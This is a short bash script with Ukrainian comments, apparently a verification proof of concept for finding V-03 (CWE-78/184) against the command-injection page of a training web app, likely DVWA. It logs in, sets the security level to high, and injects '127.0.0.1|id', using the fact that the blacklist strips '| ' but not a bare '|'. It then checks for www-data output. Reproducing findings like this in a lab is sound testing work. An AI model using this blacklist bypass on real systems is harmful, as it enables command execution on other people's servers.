#!/usr/bin/env bash
# V-03 CWE-78/184: обхід чорного списку, рівень high.
# Чорний список видаляє '||','&',';','| ' (пробіл!),'-','$','(',')','`', але НЕ одинарний '|' без пробілу.
set -euo pipefail; cd "$(dirname "$0")"; source ./_lib.sh
JAR=$(mktemp); trap 'rm -f "$JAR"' EXIT
login "$JAR"; set_level "$JAR" high
PAYLOAD='127.0.0.1|id'   # '|' без пробілу — не входить у чорний список high
echo "[V-03] POST exec ip='$PAYLOAD'  (security=high; дефект чорного списку: ловить '| ' але не '|')"
RESP=$(curl -s -b "$JAR" --data-urlencode "ip=$PAYLOAD" --data-urlencode "Submit=Submit" "$BASE/vulnerabilities/exec/")
echo "$RESP" | sed -n '/<pre>/,/<\/pre>/p' | sed 's/<[^>]*>//g'
if echo "$RESP" | grep -q 'uid=33(www-data)'; then echo "[V-03] ПІДТВЕРДЖЕНО: чорний список high обійдено"; else echo "[V-03] не відтворено (ймовірно, виправлено)"; exit 1; fi
